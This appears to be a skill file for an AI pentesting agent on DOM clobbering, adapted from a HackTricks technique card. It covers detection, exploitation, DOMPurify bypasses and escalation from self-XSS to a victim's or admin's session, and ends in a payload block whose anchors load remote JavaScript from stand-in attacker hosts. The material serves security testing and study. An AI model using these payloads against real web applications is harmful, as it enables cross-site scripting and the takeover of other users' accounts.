---
name: dom-clobbering
description: DOM clobbering — scriptless HTML injection using id/name attributes to create global DOM references that overwrite JavaScript variables or config, hijacking a script loader, sanitizer, or logic check into executing or trusting attacker values, typically reaching XSS. Triggers: code reading window.X or document.X that an injected element can shadow, HTML injection without script execution, sanitizer (DOMPurify) output reused as config. Use when markup injection can clobber a named property the app relies on.
---

# dom-clobbering — consolidated hunting skill

> **Consolidated skill (card-built).** Folded from the methodology/cards/vuln library; card sources are cited inline. The cards directory under the engagement tree is left intact.

# ═══ Technique cards (folded from methodology/cards/vuln) ═══

_1 technique card folded into this skill:_

- `dom-clobbering.md`

## Cross-references (full text lives in the sibling skill)

- `abusing-service-workers.md` — primary home: `xss` skill
- `bypassing-sop-with-iframes-2.md` — primary home: `postmessage` skill
- `dom-xss.md` — primary home: `xss` skill
- `performance.now-example.md` — primary home: `xs-leaks` skill
- `shadow-dom.md` — primary home: `xss` skill

## Cards

<!-- card:dom-clobbering.md -->
### ▸ DOM Clobbering
*source: `methodology/cards/vuln/dom-clobbering.md`*

# DOM Clobbering

`pentesting-web/xss-cross-site-scripting/dom-clobbering.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/dom-clobbering.md)

> HTML injection without script execution: attacker-controlled id/name attributes create or overwrite JavaScript globals, object properties, document properties and form fields, turning trusted-config reads into a remote script loader or breaking security-filter logic to achieve XSS.

## Fire when you see (fingerprints)
- App renders attacker HTML through a sanitizer that KEEPS id and name attributes (e.g. DOMPurify default)
- Client JS pattern var x = window.someObject || {} then uses x.prop in a sink (script.src, iframe.src, fetch, redirect)
- Filters/sanitizers that iterate element.attributes or read tagName/nodeName/parentNode
- Config read from window.<Name>Config consumed by createElement('script')
- DOMPurify version allowing cid: protocol (double-quote not URL-encoded)


## Detection
- Inject <a id=TARGET> / duplicate ids and check whether window.TARGET becomes a DOM node / HTMLCollection
- Check if the vulnerable config property is only truthiness-checked, not type-checked
- Identify URL-valued sinks that coerce a DOM node to string (anchors stringify to href)
- Test whether injection is self-XSS (own storage) or renders in another user's authenticated context


## Exploitation
- Global creation: <form id=x> makes document.x; <a href=... id=x> makes x stringify to its href (controllable string)
- Arrays/attributes: nested <a id=x>/<a id=x name=y href=...> gives x[1] and x.y; 3rd level via <form id=x name=y><input id=z value=...>; deeper via iframe srcdoc (with <style>@import to delay render) and html-encoded nested iframes
- Clobber window.someObject with <a id=someObject href=//evil/xss.js> so script.src=someObject.url loads attacker JS
- HTMLCollection-backed config: duplicate id=<Config> plus name=enabled / name=scriptUrl anchors make config.enabled truthy and config.scriptUrl an href -> remote script loader
- Filter bypass: clobber .attributes / nodeName / tagName / parentNode to break sanitizers looping those properties; <input id=attributes> inside a form hides real attributes
- Clobber document props: document.write('<img name=cookie>') overrides document.cookie; override document.body/children/querySelector
- Override getElementById/querySelector results by injecting <html>/<body>/svg<foreignobject><html> with duplicate id (hide others with CSS display:none)
- Form clobbering: textarea/button with form=<otherFormId> and formaction/formmethod to inject values and a submit button


## Escalation
- DOM clobbering primitive -> remote script loader (script.src coerces anchor to href) -> full XSS
- Break security filter -> bypass sanitization -> XSS
- Self-XSS -> stored XSS in victim/admin context by combining with IDOR/BOLA, predictable session cookies, or shared objects to store+render payload as the victim


## Bypasses
- DOMPurify cid: protocol trick: href="cid:"onerror=alert(1)//" - encoded double-quote decoded at runtime escapes the attribute to create onerror
- <input id=attributes> inside a form defeats sanitizers that inspect form.attributes
- <style>@import delay so iframe srcdoc renders before the script reads the clobbered value


## Payloads
```
<a id=someObject href=//malicious-website.com/malicious.js></a>
<a id=PixelAnalyticsConfig></a><a id=PixelAnalyticsConfig name=enabled></a><a id=PixelAnalyticsConfig name=scriptUrl href=https://attacker.tld/xss.js></a>
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="cid:"onerror=alert(1)//">
<form id=x name=y><input id=z value=controlled></form><form id=x></form>  // x.y.z.value
<div style=display:none id=cdnDomain>test</div><html id=cdnDomain>clobbered</html>  // getElementById/querySelector hijack
<textarea form=id-other-form name=info>";alert(1);//</textarea><button form=id-other-form formaction=/edit formmethod=post>
```


## Tools
- DOMPurify (both the sanitizer being bypassed and reference for cid: behavior)


## Notes
- Only embed, form, iframe, image, img, object can clobber globals via the name attribute
- form element stringifies to [object HTMLFormElement]; anchor stringifies to its href - anchors are what give a controllable string value
- Exploitable because code checks truthiness not types, duplicate ids produce HTMLCollection, name attrs become collection members, and URL sinks coerce nodes to strings
- CSP allowing the target origin (or no restrictive script-src) is required for the loaded script to run


## Related
- iframes-in-xss-and-csp.md (form attributes-clobbering CTF example)
- Bypassing CSP via DOM clobbering
- DOMPurify bypass chains

---

